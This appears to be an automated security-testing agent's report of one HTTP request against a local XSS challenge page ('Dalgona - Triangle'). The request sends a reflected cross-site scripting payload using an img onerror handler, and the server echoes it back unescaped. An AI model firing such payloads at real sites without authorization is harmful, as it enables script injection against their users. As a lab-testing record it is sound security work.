# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: test_img_onerror_with_string_c
- **Call ID**: 3Io3VaQ4kXS6Tr9Q0q94PC5PHBx

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name="><img src=x onerror=alert('XS'+'S')>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32823/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32823/page)
[info] request packet (243 bytes):
GET /page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28%27XS%27%2B%27S%27%29%3E HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32823 is open
[info] dns: 275ns, connect: 233.359µs, server: 199.898637ms, total: 201.352728ms
[info] response: HTTP/1.0 200 OK (body size: 937)
[info] response packet [size:1092] saved to /home/djx/yakit-projects/temp/http-response-4055556329.txt
[info] response packet (1092 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:31:58 GMT
Content-Length: 937


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert('XS'+'S')>">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
